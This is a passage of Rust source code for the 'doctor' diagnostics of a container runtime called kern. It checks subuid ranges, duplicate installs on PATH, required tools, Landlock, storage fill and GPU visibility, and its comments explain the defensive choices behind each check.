/// from being read as an option, plus a length cap. Anything else is not sanitised or escaped: kern
/// falls back to the NUMERIC uid, which `/etc/subuid` accepts, is always correct, and cannot carry a
/// payload. Rejecting into a safe value beats quoting, because a quoted hostile name would still be
/// a hostile name in the file the operator ends up editing.
fn is_pasteable_username(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 32
        && !name.starts_with('-')
        && name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'-'))
}

/// The identities under which `/etc/subuid` may legitimately carry THIS uid's allocation, most
/// specific first: the login name from `/etc/passwd`, which is what `useradd` and a distro's own
/// tooling write, and the numeric uid, which shadow-utils also accepts.
///
/// `$USER` is deliberately NOT one of them. It is environment, so it is whatever the caller decided:
/// it can name a different account than the one we are running as, and it can be absent entirely
/// (a container, `sudo` without `-E`, a CI runner, any daemon). Both of those were real defects
/// here, and the second was reported from the field: with `USER` unset the lookup searched for lines
/// beginning with `":"`, matched nothing, and `doctor` told an operator whose map was perfectly fine
/// that `--uid-range` would fall back to a single-uid map. The tool people run BEFORE anything else
/// was the one lying.
///
/// Pure and total on purpose: the caller supplies `/etc/passwd`, so the table can be tested without
/// a matching account existing on the machine running the tests.
fn subid_identities(uid: u32, passwd: &str) -> Vec<String> {
    let mut out = Vec::new();
    if let Some(name) = passwd.lines().find_map(|l| {
        let mut f = l.split(':');
        let name = f.next()?;
        // Fields are name:passwd:uid:gid:..., so the uid is the one after the placeholder.
        let found: u32 = f.nth(1)?.trim().parse().ok()?;
        (found == uid && !name.is_empty()).then(|| name.to_string())
    }) {
        out.push(name);
    }
    out.push(uid.to_string());
    out
}

/// True when `/etc/subuid` carries an allocation for any of `ids`. A line is `name:start:count`, so
/// the identity must match up to the first colon and not merely be a prefix of a longer name:
/// `kern:100000:65536` is not an allocation for `ke`.
fn has_subid_allocation(subuid: &str, ids: &[String]) -> bool {
    subuid
        .lines()
        .filter_map(|l| l.split(':').next())
        .any(|owner| ids.iter().any(|id| owner.trim() == id))
}

/// The first start at or above 100000 that no line of `/etc/subuid` or `/etc/subgid`
/// reaches, so the line `doctor` prints never hands out a range a peer already owns.
///
/// A fixed `100000` was the classic default and the WRONG one on any host where a user already has
/// it (the usual first allocation): `root:100000:65536` next to `alex:100000:65536` maps uid 101 of
/// a root box and uid 101 of alex's rootless box to the same host uid, so the two users' boxes are
/// no longer separated. The start is where the highest range ends, which is where `useradd` puts
/// the next one. Unparsable lines are skipped, never guessed at.
fn free_subid_start(files: &[&str]) -> u64 {
    files
        .iter()
        .flat_map(|f| f.lines())
        .filter_map(|l| {
            let mut it = l.trim().split(':');
            let _owner = it.next()?;
            let start: u64 = it.next()?.trim().parse().ok()?;
            let count: u64 = it.next()?.trim().parse().ok()?;
            start.checked_add(count)
        })
        .fold(100_000, u64::max)
}

/// The half of the missing-helpers warning that is not about convenience, as a function of the
/// caller's inherited groups so both of its branches have a test.
///
/// Empty means empty: a caller carrying nothing loses nothing to the single-uid map on this axis,
/// and warning them about a hazard they do not have is the noise that teaches readers to skip the
/// row that matters.
fn inherited_groups_note(inherited: &[u32]) -> String {
    if inherited.is_empty() {
        return String::new();
    }
    format!(
        " Every container here also keeps the {} supplementary group(s) you carry (gid {}) and \
         reaches anything on the host they open: the kernel refuses the single-uid map until \
         `setgroups` is denied, and will not allow it again afterwards. `--no-uid-range` asks for \
         this deliberately; a host without the helpers does not.",
        inherited.len(),
        join_short(&inherited.iter().map(u32::to_string).collect::<Vec<_>>()),
    )
}

/// The uid-range row for real root, as a function of whether root has its own `/etc/subuid` row.
fn root_uid_range_row(has_row: bool, free_start: u64) -> R {
    if has_row {
        return R::ok(
            "uid range: as root, a container's ids map onto root's own /etc/subuid range".into(),
        );
    }
    R::ok_note(
        "uid range: as root, a container's ids are the host's own, as under rootful Docker",
        &format!(
            "an image that chowns to uid 101 writes host uid 101; for ids no host user owns: \
             `echo root:{free_start}:65536 | sudo tee -a /etc/subuid /etc/subgid`"
        ),
    )
}

fn check_uid_range() -> R {
    // SAFETY: `getuid` is infallible and takes no arguments.
    let uid = unsafe { libc::getuid() };
    let passwd = std::fs::read_to_string("/etc/passwd").unwrap_or_default();
    let ids = subid_identities(uid, &passwd);
    let has_helper = which("newuidmap") && which("newgidmap");
    let has_subid = std::fs::read_to_string("/etc/subuid")
        .map(|s| has_subid_allocation(&s, &ids))
        .unwrap_or(false);
    // REAL ROOT WRITES ITS OWN MAPS (`kern_isolation`'s `root_id_range`): it needs no helper and no
    // row, so neither is a missing step here. What the row changes is WHICH host ids a box gets.
    if kern_isolation::is_initial_root() {
        let start = if has_subid {
            0
        } else {
            let subuid = std::fs::read_to_string("/etc/subuid").unwrap_or_default();
            let subgid = std::fs::read_to_string("/etc/subgid").unwrap_or_default();
            free_subid_start(&[&subuid, &subgid])
        };
        return root_uid_range_row(has_subid, start);
    }
    if has_helper && has_subid {
        return R::ok("--uid-range / --user / --ssh: newuidmap + /etc/subuid present".into());
    }
    // Emit the two EXACT commands, not "install uidmap and add an allocation". kern deliberately does
    // NOT write `/etc/subuid`/`/etc/subgid` itself: it is global state shared with shadow-utils and
    // Podman, needs root, and a range overlapping a peer's allocation corrupts that peer's map. kern
    // reports what an operator (or their Ansible) applies; it stays a consumer of the mapping.
    //
    // The pasted name is the one from `/etc/passwd`, checked against the same allowlist that used to
    // guard `$USER`: `/etc/passwd` is root-owned, but a name kern will not print is, for this
    // function, a name that is not there, and the numeric uid behind it is always accepted by
    // shadow-utils and cannot carry a shell metacharacter into the line the reader is invited to run.
    let who = ids
        .iter()
        .find(|id| is_pasteable_username(id))
        .cloned()
        .unwrap_or_else(|| uid.to_string());
    let mut steps: Vec<String> = Vec::new();
    if !has_helper {
        // Do NOT hardcode `apt`: the package and command differ per distro. Name the capability and
        // give the Debian command as the example, so the hint is never wrong on Fedora/Arch/Alpine.
        steps.push(
            "install the `newuidmap`/`newgidmap` helpers (Debian/Ubuntu: `sudo apt install uidmap`; \
             Fedora/Arch/openSUSE ship them in `shadow-utils`/`shadow`)"
                .into(),
        );
    }
    if !has_subid {
        let subgid = std::fs::read_to_string("/etc/subgid").unwrap_or_default();
        let subuid = std::fs::read_to_string("/etc/subuid").unwrap_or_default();
        let start = free_subid_start(&[&subuid, &subgid]);
        steps.push(format!(
            "`echo {who}:{start}:65536 | sudo tee -a /etc/subuid /etc/subgid`"
        ));
    }
    // AND THE PART THAT IS NOT ABOUT CONVENIENCE. Without the helpers EVERY box on this host takes
    // the single-uid map, not just the three flags named above, and that map is the one the kernel
    // will not write until `/proc/self/setgroups` is `deny`. After `deny` the clear in
    // `drop_caps_around_identity` is EPERM for the life of the namespace, so the box keeps the
    // caller's inherited supplementary groups: unmapped and unnameable inside, still counted by
    // every permission check outside. Measured 2026-11-11 over six orderings, none of which drops
    // them, with the ranged map as the positive control that does.
    //
    // `--no-uid-range` reaches the same place and is CONSENT: it names that map in as many words.
    // This host does not, so the one honest thing is to say it here, and to say it with a number
    // read from the caller rather than a conditional the reader has to evaluate. Same spelling of
    // "the groups this caller carries" as everywhere else in the crate.
    let primary = unsafe { libc::getgid() };
    let inherited: Vec<u32> = crate::gpu_grant::Caller::current()
        .gids
        .into_iter()
        .filter(|gid| *gid != primary)
        .collect();
    let groups = inherited_groups_note(&inherited);
    R::Warn(
        "newuidmap/newgidmap or /etc/subuid missing: `--uid-range`, `--user` and `--ssh` get one uid"
            .into(),
        format!(
            "so an official image that chowns to a service user (redis, postgres, nginx) fails at \
             start.{groups} Fix: {}",
            steps.join(", then ")
        ),
    )
}

/// Is there MORE THAN ONE kern on this machine, and do they agree on a version?
///
/// A field report on a Windows host found three: `0.6.32` inside the WSL distro named `kern`,
/// `0.20.0` in `~/.local/bin` and `0.9.2` in `/usr/local/bin`, with nothing anywhere saying so. The
/// one that answers is whichever `PATH` reaches first, so a user who upgraded one of them kept
/// hitting a defect that had been fixed months earlier, and the upgrade appeared not to work. kern
/// already refuses to be silent about far smaller surprises, and this one costs hours.
///
/// SCOPE AND ITS LIMITS, stated rather than implied. This walks `PATH` and the two directories the
/// installer writes, and it CANNOT see across a WSL boundary: a `kern.exe` on the Windows side talks
/// only to its own distro, and from inside a distro that other binary is not on any path this
/// process can read. So a clean row here does not mean "one kern on this computer", it means "one
/// kern reachable from this shell", and the row says exactly that rather than the stronger claim.
///
/// FAILURE MODES considered, in order:
///   * A file named `kern` that is NOT kern (a script, a different project). Its `--version` will not
///     start with `kern `, and it is reported as present-but-foreign instead of being counted as a
///     second install, because calling it a kern would be the same invented measurement this file
///     refuses elsewhere.
///   * The SAME binary reached twice (a symlink from `~/.local/bin` to `/usr/local/bin`, or a `PATH`
///     that lists a directory twice). Deduped by CANONICAL path, so a symlink farm is one install.
///   * A binary that hangs. Bounded: the child is spawned with a pipe and reaped, and a version that
///     does not arrive leaves the entry unversioned rather than blocking `doctor` forever.
///   * A directory on `PATH` that cannot be read. Skipped silently: an unreadable `PATH` entry is the
///     user's business and says nothing about kern.
///
/// 🔐 WHAT THIS WIDENS, stated rather than left to be discovered. Running `kern` executes whichever
/// binary `PATH` reaches FIRST; this check executes EVERY candidate on it, including ones in later
/// directories that an ordinary invocation would never reach. So a hostile file named `kern` in a
/// late `PATH` entry, which previously sat there unexecuted, is run by `kern doctor`. The attacker
/// must already be able to write to a directory the user has put on their own `PATH`, and from there
/// the usual move is to be FIRST rather than last, so the widening is real but narrow. It is paid for
/// deliberately: the check found a 19-minor-version skew on the first machine it ran on, which is the
/// class of defect that costs hours and leaves no trace.
///
/// What bounds the hostile case: no shell and a fixed argv, `stdin` closed, `stderr` discarded, a
/// hard deadline after which the child is killed AND reaped, at most `READ_MAX` bytes read and only
/// the first line of them used, and every control character stripped from what reaches the message.
///
/// Read-only and allocation-light: at most one `exec` per distinct candidate, and the common case
/// (one kern) does one.
fn check_duplicate_installs() -> R {
    use std::collections::BTreeMap;
    use std::path::PathBuf;

    /// `<dir>/kern` if it exists and is executable by this user, canonicalised.
    ///
    /// Canonicalisation is the dedupe key and not a cosmetic: `~/.local/bin/kern` is very often a
    /// symlink to the real file, and counting both would invent a conflict that does not exist.
    fn candidate(dir: &std::path::Path) -> Option<PathBuf> {
        let p = dir.join("kern");
        let meta = std::fs::metadata(&p).ok()?;
        if !meta.is_file() {
            return None;
        }
        // Executable by SOMEBODY is the cheap, portable test here. A file on `PATH` that is not
        // executable is not what the shell would run, so it is not a competing install.
        use std::os::unix::fs::PermissionsExt;
        if meta.permissions().mode() & 0o111 == 0 {
            return None;
        }
        std::fs::canonicalize(&p).ok()
    }

    /// The `--version` line of a candidate, or `None` when it does not answer or is not kern.
    ///
    /// NOT A SHELL, and the argv is fixed: nothing from `PATH` reaches a shell here. The binary is
    /// one the user's own shell would already run by typing `kern`, so executing it is not a new
    /// exposure; what would be new is letting it block `doctor`, which the wait below prevents.
    fn version_of(p: &std::path::Path) -> Option<String> {
        use std::io::Read;
        use std::time::{Duration, Instant};
        /// A `--version` that has not answered in this long is not going to, and `doctor` is not
        /// going to wait for it. Generous for a cold page-in of a static binary off a slow disk,
        /// and still imperceptible on the common path where there is nothing to wait for.
        const BUDGET: Duration = Duration::from_millis(1500);
        /// Enough for a version line many times over, and a hard bound on what a hostile binary can
        /// make `doctor` hold. Only the FIRST line is used, so nothing beyond this can matter.
        const READ_MAX: usize = 4096;

        let mut child = std::process::Command::new(p)
            .arg("--version")
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::null())
            .spawn()
            .ok()?;

        // ACTUALLY BOUNDED, and the first version of this only CLAIMED to be. It used `output()`,
        // which blocks until the child closes its pipes: a binary on `PATH` that never exits hung
        // `kern doctor` with no way out but Ctrl-C, on the one command a user runs precisely when
        // something is already wrong. Polling `try_wait` is the std-only way to put a deadline on a
        // child without a thread or a dependency; the sleep is short enough that a normal
        // `--version` (sub-millisecond) is not measurably delayed by it.
        let deadline = Instant::now() + BUDGET;
        let status = loop {
            match child.try_wait() {
                Ok(Some(s)) => break Some(s),
                Ok(None) => {
                    if Instant::now() >= deadline {
                        break None;
                    }
                    std::thread::sleep(Duration::from_millis(5));
                }
                Err(_) => break None,
            }
        };
        let Some(status) = status else {
            // KILLED AND REAPED, both. A kill without the wait leaves a zombie for the rest of the
            // process's life, which on a long-lived embedder is a leak `doctor` would be creating
            // while reporting on hygiene.
            let _ = child.kill();
            let _ = child.wait();
            return None;
        };
        if !status.success() {
            return None;
        }
        // Read AFTER the exit, so the pipe is closed and this cannot block. Bounded regardless: a
        // child that exited having written more than `READ_MAX` is truncated rather than trusted.
        let mut buf = Vec::new();
        if let Some(mut out) = child.stdout.take() {
            let _ = out.by_ref().take(READ_MAX as u64).read_to_end(&mut buf);
        }
        let text = String::from_utf8_lossy(&buf);
        let line = text.lines().next().unwrap_or_default().trim();
        // A FOREIGN `kern` IS NOT A SECOND INSTALL. Only a binary that identifies itself as kern is
        // counted, for the same reason the MCP server verifies its binary before quoting its version.
        //
        // The version is used in a message, so it is bounded and stripped of anything that could
        // forge kern's own output. A service name cannot reach this (compose validates its alphabet
        // at parse time), but THIS string comes from an arbitrary executable on `PATH`, which is the
        // one input here that nothing upstream constrains.
        let v = line.strip_prefix("kern ")?.trim();
        let clean: String = v
            .chars()
            .filter(|c| !c.is_control())
            .take(64)
            .collect::<String>()
            .trim()
            .to_string();
        (!clean.is_empty()).then_some(clean)
    }

    // `PATH` first, in order, then the two directories the installer writes even when they are not
    // on `PATH` - an install that is not reachable today becomes reachable the moment a shell adds
    // the directory, and it is exactly the one a user forgets.
    let mut dirs: Vec<PathBuf> = crate::global_env("PATH")
        .map(|p| std::env::split_paths(&p).collect())
        .unwrap_or_default();
    if let Some(home) = crate::global_env("HOME") {
        dirs.push(PathBuf::from(&home).join(".local").join("bin"));
    }
    dirs.push(PathBuf::from("/usr/local/bin"));

    // Canonical path -> version. `BTreeMap` for a deterministic row: a verdict that reorders itself
    // between runs is one a reader cannot diff.
    let mut found: BTreeMap<PathBuf, Option<String>> = BTreeMap::new();
    for d in &dirs {
        if let Some(real) = candidate(d) {
            found.entry(real).or_insert_with_key(|p| version_of(p));
        }
    }

    duplicate_install_verdict(&found, crate::commands::in_wsl())
}

/// The verdict, as a PURE function of what was found, so it can be driven over its whole input space.
///
/// Split out from the probe deliberately: a verdict built inline inside an IO probe can only ever be
/// exercised on the state the test machine happens to be in, which is the shape this codebase has
/// already been bitten by (a row that walked THIS host's answer instead of enumerating the answers).
/// Four inputs decide everything here - no entries, one kern, several kerns agreeing, several
/// disagreeing - times the presence of a foreign binary, and every one of them is asserted below.
fn duplicate_install_verdict(
    found: &std::collections::BTreeMap<std::path::PathBuf, Option<String>>,
    in_wsl: bool,
) -> R {
    use std::path::PathBuf;
    // TWO DIFFERENT HAZARDS, AND THEY ARE NOT THE SAME ROW. A second kern is a version question; a
    // file named `kern` that is not kern SHADOWS kern and answers nothing it was asked. Counting the
    // second as "a kern binary disagreeing on version" would be a false statement about what it is,
    // so they are separated here and the row names whichever is present.
    let (kerns, foreign): (Vec<_>, Vec<_>) = found.iter().partition(|(_, v)| v.as_ref().is_some());
    let list = |entries: &[(&PathBuf, &Option<String>)]| -> String {
        entries
            .iter()
            .map(|(p, v)| match v.as_deref() {
                Some(ver) => format!("{} ({ver})", p.display()),
                None => format!("{}", p.display()),
            })
            .collect::<Vec<_>>()
            .join(", ")
    };
    let foreign_note = if foreign.is_empty() {
        String::new()
    } else {
        format!(
            " A file named `kern` that does not identify itself as kern is on the path too ({}): \
             whichever comes first is what your shell runs, so it can shadow kern entirely",
            list(&foreign)
        )
    };

    let mut versions: Vec<&str> = kerns.iter().filter_map(|(_, v)| v.as_deref()).collect();
    versions.sort_unstable();
    versions.dedup();

    if kerns.len() <= 1 {
        if foreign.is_empty() {
            return R::ok("one kern reachable from this shell".into());
        }
        // The foreign file is the whole finding here: there is one kern, and something is sitting
        // next to it under the same name.
        return R::Warn(
            "a file named `kern` that is not kern is reachable".into(),
            foreign_note.trim_start().to_string(),
        );
    }
    // ONE VERSION IN TWO PLACES IS NOT A DEFECT, so it is not a warning. It is worth printing because
    // an upgrade has to reach both, but nothing is behaving unexpectedly today.
    if versions.len() <= 1 {
        return R::Ok(
            format!("{} kern binaries reachable, same version", kerns.len()),
            format!(
                "{} - an upgrade has to reach every one of them.{foreign_note}",
                list(&kerns)
            ),
        );
    }
    // THE WINDOWS SIDE EXISTS ONLY INSIDE WSL. The sentence about a `kern.exe` this row cannot see was
    // printed on every host, so a native Linux machine was told to run a Windows command (`kern wsl
    // list --probe`) about distros it does not have. `in_wsl` is passed in rather than read here so
    // the test can ask both answers on whatever machine it runs on.
    let wsl_note = if in_wsl {
        " A `kern.exe` on the Windows side of WSL is NOT visible from here and is counted by neither \
         number; run `kern wsl list --probe` from Windows to compare the distros."
    } else {
        ""
    };
    R::Warn(
        format!(
            "{} kern binaries reachable and they DISAGREE on version",
            kerns.len()
        ),
        format!(
            "{} - `PATH` order decides which one answers, so a fix you installed in one is \
             invisible from the other. Remove the stale ones, or put the one you want first.\
             {wsl_note}{foreign_note}",
            list(&kerns)
        ),
    )
}

fn check_tools() -> Vec<R> {
    vec![
        // Required for the OCI pull path.
        tool_req("tar", "kern pull / --image", "install GNU tar >= 1.27"),
        tool_req("curl", "kern pull / --image", "install curl"),
        // Images whose layers are zstd-compressed (some official ones are, e.g. apache/airflow 3.4)
        // do not pull without it, and the pull only said so at the first such image.
        tool_opt(
            "zstd",
            "kern pull of images with zstd-compressed layers",
            "",
            "install zstd (apt install zstd / dnf install zstd / apk add zstd); gzip images pull without it",
        ),
        // NO `sshd` ROW: `--ssh` starts the sshd of the box's IMAGE (`kern_isolation::ssh` looks in
        // the box's own root), so the host's copy was a reading of something kern does not use. It
        // warned on a WSL2 host without one, where `--ssh` works with an image that has it, and it
        // said "found" on a Mac, where that proved nothing (measured on both, 30/11).
        // INFORMATION, NOT A WARNING: only `-v sshfs://` volumes need it, and a host without it
        // runs every box. As a warning it was one of the two on a clean WSL2 host (18/11), which
        // trains a reader to skip the yellow lines that do matter (pasta, below, stays a warning).
        if which("sshfs") {
            R::Ok("sshfs: found (-v sshfs:// network volumes)".into(), String::new())
        } else {
            R::Ok(
                "sshfs: not installed (optional: only -v sshfs:// network volumes need it)".into(),
                "install sshfs to use them, or use nfs/smb".into(),
            )
        },
        tool_opt(
            "pasta",
            // A BOX AND A POD: since a box reaches the internet by default, as a Docker container
            // does, its outbound IS this tool. MEASURED with pasta off the PATH: `kern run alpine
            // wget example.com` warned "no outbound - pasta (passt) is not installed" and could not
            // resolve the name; with it, the same box reaches the internet. The row said a plain box
            // was loopback-only whatever pasta does, which was the default before.
            "internet for containers and pods",
            "`--net none` starts a container without a network; `--net host` gives it this \
             computer's own",
            // WHERE THERE IS NO PACKAGE, THE SOURCE: Ubuntu 22.04 has none, and that is every Jetson on
            // L4T 36 (`apt-cache policy passt`: no candidate, measured on an Orin), so the line ended at
            // an `apt` error. passt builds with `make` alone: 20 s there, and the box then reached the
            // internet. passt.top's static builds are x86_64 only.
            "install passt (apt install passt / dnf install passt / apk add passt / zypper \
             install passt; with no package, as on Ubuntu 22.04 and a Jetson: `git clone \
             https://passt.top/passt && cd passt && make && sudo make install`); without it \
             containers and pods have no internet (no apk add / pip install), and kern warns at \
             each start",
        ),
        landlock(),
    ]
}

/// Does this kernel have Landlock, the LSM behind `--landlock-rw`?
///
/// A box already warns at start when it is missing, and then runs with namespaces + seccomp only.
/// That is honest, but it arrives after you have decided to rely on the confinement. `doctor` is the
/// preflight that answers "will boxes run here?", so it has to answer this too. It matters most
/// exactly where kern is aimed: measured on three ARM boards (Raspberry Pi OS 6.6, Jetson 5.15-tegra,
/// Arduino UNO Q 6.16), NONE of them ships Landlock, and Raspberry Pi OS says so outright with
/// `# CONFIG_SECURITY_LANDLOCK is not set`.
fn landlock() -> R {
    match kern_isolation::landlock_abi() {
        Some(v) => R::ok(format!(
            "Landlock: ABI v{v} (--landlock-rw enforces a write allowlist)"
        )),
        // The wording tracks the runtime, which is FAIL-CLOSED: a box that passes `--landlock-rw`
        // here is REFUSED, not run unconfined. Saying "accepted" would put doctor and the box on
        // opposite sides of the same question, which is the defect class this project keeps paying
        // for: a message that describes behaviour the code no longer has.
        None => R::Warn(
            "Landlock: absent - --landlock-rw REFUSES to run here, on `box` and on `run` (fail-closed)"
                .into(),
            "commands WITHOUT that flag are unaffected: a container still gets namespaces + \
             seccomp + cgroups. For the path allowlist you need a kernel with \
             CONFIG_SECURITY_LANDLOCK=y (and `lsm=...,landlock` if your distro gates it)"
                .into(),
        ),
    }
}

fn tool_req(bin: &str, what: &str, hint: &str) -> R {
    if which(bin) {
        R::ok(format!("{bin}: found ({what})"))
    } else {
        R::Fail(format!("{bin}: MISSING - needed for {what}"), hint.into())
    }
}

/// `what` NAMES THE CAPABILITY AND NOTHING ELSE, because it is substituted into two different
/// sentences: "found (`what`)" and "not found - `what` unavailable". A `what` carrying a clause
/// reads correctly in the first and is broken English in the second, which is what pasta's did:
/// "not found - pod outbound networking (NAT + DNS); a plain box is loopback-only, `--net` gives it
/// the host's unavailable" (the wording of that time). Any qualification goes in `note`, which is a line of its own, and the
/// not-found branch does not need it because `hint` is already that line there.
fn tool_opt(bin: &str, what: &str, note: &str, hint: &str) -> R {
    if which(bin) {
        R::Ok(format!("{bin}: found ({what})"), note.to_string())
    } else {
        R::Warn(
            format!("{bin}: not found - {what} unavailable"),
            hint.into(),
        )
    }
}

/// Whether another user of this computer gets into what kern keeps. Every command closes it ([`crate::storemode::close`]),
/// this one too: what is open here could not be closed.
fn check_store_is_private() -> R {
    let open = crate::storemode::still_open();
    let Some((dir, mode)) = open.first() else {
        return R::ok("kern's data and images: only this user can open them".to_string());
    };
    let more = match open.len() {
        1 => String::new(),
        n => format!(", and {} more", n - 1),
    };
    R::Warn(
        format!("{} lets other users of this computer in (mode {mode:o}{more})", dir.display()),
        format!(
            "kern could not close it (a file system without permissions, or read-only): `chmod 700 {}`, or keep the data \
             elsewhere with `kern config set data_dir <path>`",
            dir.display()
        ),
    )
}

/// How full the two places kern writes to are, and what fails when one fills.
///
/// THE DISK: the filesystem under kern's data root (`$XDG_DATA_HOME/kern`, else
/// `~/.local/share/kern`), where volumes, builds, kept boxes and the sandbox history live. Measured
/// at the nearest directory that exists, so a host that never stored anything is still answered.
///
/// THE LOG STORE: `$XDG_RUNTIME_DIR/kern/logs`, a tmpfs in RAM on a desktop, where every detached
/// box's output goes. When it is full the box keeps running and its output is DROPPED, with a line
/// in its log saying how much; a row says so before it happens.
///
/// Read-only, as this module promises: nothing is created (the logs directory is only looked for),
/// and the live box set is not asked for, because listing it prunes dead records as a side effect.
/// Yellow (`!`) from [`crate::logview::FILL_WARN_PCT`], with the words for the red band from
/// [`crate::logview::FILL_CRIT_PCT`].
fn check_storage() -> Vec<R> {
    use crate::logview::{FILL_CRIT_PCT, FILL_WARN_PCT};
    let mut out = Vec::new();
    let near = |p: &std::path::Path| -> Option<std::path::PathBuf> {
        p.ancestors()
            .find(|a| a.is_dir())
            .map(std::path::Path::to_path_buf)
    };
    let root = crate::keepbox::data_root();
    if let Some((root, dir)) = root.as_deref().and_then(|r| near(r).map(|d| (r, d))) {
        let d = dir.to_string_lossy();
        if let Some((pct, avail)) = crate::commands::fs_fill(&d) {
            let free = crate::commands::human_bytes(avail);
            let what = format!("disk: {pct} % full, {free} free");
            // THE DATA ROOT, NAMED AS ITSELF: before the first volume or build it does not exist,
            // and the disk is measured at its nearest existing parent. Naming that parent as where
            // the volumes live (`/root/.local/share` under `sudo`, measured) would be untrue.
            let where_ = if root == dir.as_path() {
                format!(
                    "volumes, builds and kept containers are in {}",
                    root.display()
                )
            } else {
                format!(
                    "volumes, builds and kept containers will be in {} (not created yet)",
                    root.display()
                )
            };
            out.push(if pct >= FILL_WARN_PCT {
                R::Warn(
                    what,
                    format!(
                        "{}a pull, a build or a volume write fails when it is full: `kern gc` \
                         frees build layers and leftovers, `kern gc --images` deletes the \
                         images no container uses ({where_})",
                        if pct >= FILL_CRIT_PCT {
                            "NEARLY FULL. "
                        } else {
                            ""
                        }
                    ),
                )
            } else {
                R::ok_note(&what, &where_)
            });
        }
    }
    // The filesystem the disk row above measured, to say a log store on the same one ONCE.
    let disk_dev = root
        .as_deref()
        .and_then(near)
        .and_then(|d| std::fs::metadata(d).ok())
        .map(|m| std::os::unix::fs::MetadataExt::dev(&m));
    if let Some(dir) = crate::registry::existing_logs_dir() {
        let same_disk = disk_dev.is_some()
            && std::fs::metadata(&dir)
                .ok()
                .map(|m| std::os::unix::fs::MetadataExt::dev(&m))
                == disk_dev;
        if let Some((pct, _)) = crate::commands::fs_fill(&dir.to_string_lossy()) {
            let (files, bytes) = std::fs::read_dir(&dir)
                .map(|rd| {
                    rd.flatten()
                        .filter_map(|e| e.metadata().ok())
                        .filter(std::fs::Metadata::is_file)
                        .fold((0usize, 0u64), |(n, b), m| {
                            (n + 1, b.saturating_add(m.len()))
                        })
                })
                .unwrap_or((0, 0));
            let what = format!(
                "log store: {pct} % full, {} in {files} file(s)",
                crate::commands::human_bytes(bytes),
            );
            // ON THE DISK ABOVE, SAID ONCE: the logs are in the data root by default, so their fill
            // IS the disk row's, and warning twice made one full disk read as two problems.
            out.push(if pct >= FILL_WARN_PCT && !same_disk {
                R::Warn(
                    what,
                    format!(
                        "{}when it is full a container keeps running but its output is DROPPED, \
                         and its log says how much: `kern prune` frees the logs of containers \
                         that ended ({})",
                        if pct >= FILL_CRIT_PCT {
                            "NEARLY FULL. "
                        } else {
                            ""
                        },
                        dir.display()
                    ),
                )
            } else {
                R::ok_note(
                    &what,
                    &format!(
                        "{}{}: container output, 32 MiB each by default (`kern logs \
                         --all`)",
                        dir.display(),
                        if same_disk { ", on the disk above" } else { "" }
                    ),
                )
            });
        }
    }
    let records = std::fs::read_dir(crate::builds::builds_dir()).map_or(0, |d| d.flatten().count());
    let keep = crate::config::load_cached(None).is_ok_and(|c| c.kern.build_keep.is_some());
    out.extend(build_history_row(records, keep));
    out
}

/// A build history longer than anyone reads, with the command that keeps it short. Nothing on a short one
/// or where `[kern] build_keep` already says how many: there is nothing to do.
fn build_history_row(records: usize, keep_is_set: bool) -> Option<R> {
    const MANY: usize = 1_000;
    (records > MANY && !keep_is_set).then(|| {
        R::ok_note(
            &format!("build history: {records} builds, all kept"),
            &format!("to keep only the newest {MANY}: `kern config set build_keep {MANY}`"),
        )
    })
}

fn check_kernel() -> R {
    let ver = std::fs::read_to_string("/proc/sys/kernel/osrelease")
        .map(|s| s.trim().to_string())
        .unwrap_or_else(|_| "unknown".into());
    R::ok(format!("kernel: {ver}"))
}

/// Which GPUs this host has, and what `kern box --gpus` can actually hand to a box.
///
/// THIS ROW USED TO DESCRIBE THE DIRECTION kern DOES NOT TAKE. It read
/// `card0 NVIDIA 0x2d04 (nvidia): TIER-SOFT, no device-level partition found`, which is the
/// vocabulary of device-level partitioning, and this function was framed on "what a VRAM cap would
/// be worth on each GPU present". Both described a mechanism kern does not have, and the framing
/// carried a sentence that has since expired on its own terms: it said that `kern box --help` has
/// no `--gpus`, and it does. A line that stayed true for yesterday's world is worse than a missing
/// one, because a reader believes it.
///
/// So the row answers the question a reader actually arrives with, in the order they need it:
/// which cards are here, which of them `--gpus` can name, whether the grant would succeed for
/// THIS caller, and which groups it would need. Every one of those comes from
/// [`crate::gpu_grant`], the same code the flag runs, because a second place that decided whether
/// a grant is possible would be the derived-condition-in-two-places defect this repo keeps paying
/// for: doctor would say yes on a host where the box says no.
///
/// EVERY ROW IS AN OK UNLESS THE HOST IS ACTUALLY BROKEN. A warning that is true of every host
/// teaches a reader to skim past `!`, and the rows that must be read, unprivileged userns
/// restricted and no cgroup delegation, are in the same list. A card kern cannot grant is a fact
/// about kern, not a fault of the host, so it is an OK that says so.
///
/// The row for a host with no DRM card, which is the majority of hosts and was ALSO the row a
/// machine with a 12 GB card got.
///
/// `root` IS A PARAMETER so both shapes can be asserted on any host. The test that guarded this
/// before could only act on a host with no GPU: it looked for a row starting with a wording the
/// code no longer prints, so on every developer machine and on CI it iterated the rows, matched
/// nothing, and passed. A check that cannot fail where it runs is the shape of a false green.
///
/// `gpu none` is right where there is nothing. On a WSL2 guest it was the line that told the
/// operator of an RTX 3060 that they had no card, so where a GPU is present in a shape kern does
/// not read, the verdict names the two things kern looked for and the note names what is there.
///
/// AND THE THIRD SHAPE IS INSIDE A BOX, measured on 2026-11-12 by running this binary in one of its
/// own boxes with `--gpus device=0` and a bind of itself:
///
/// ```text
/// kern doctor          ->  gpu none: no DRM card on this host, so there is nothing for --gpus
/// kern box --plan --gpus device=0  ->  gpu grant: --gpus device=0 is 0000:01:00.0
/// ```
///
/// Two surfaces of the same binary, one after the other, contradicting each other. `detect` reads
/// `/sys/class/drm`, which a box masks, while the grant reads `/proc/driver/nvidia/version` and
/// `/dev/nvidia*`, which a granted box HAS. So "there is nothing for --gpus to hand over" was false
/// exactly where a nested caller would act on it, and the same holds on any host whose `/sys` is
/// restricted while its device nodes are not.
///
/// The condition is not a guess, it is the resolver: if a grant resolves under this root, the row
/// says the driver and the nodes are here and the DRM view is what is missing.
fn no_card_row(root: &std::path::Path) -> R {
    // THE GRANT FIRST, because it is the stronger fact: a resolvable grant means `--gpus` works
    // here whatever `/sys` shows. On a host with no driver this fails at the version file, which is
    // one `read` and the majority case.
    if let Ok(grant) = crate::gpu_grant::resolve_under(root, crate::gpu_grant::ElfClass::native()) {
        let nodes: usize =
            grant.shared.len() + grant.cards.iter().map(|c| c.nodes.len()).sum::<usize>();
        return R::ok_note(
            "gpu: no DRM card is visible and the driver and its device nodes are",
            &format!(
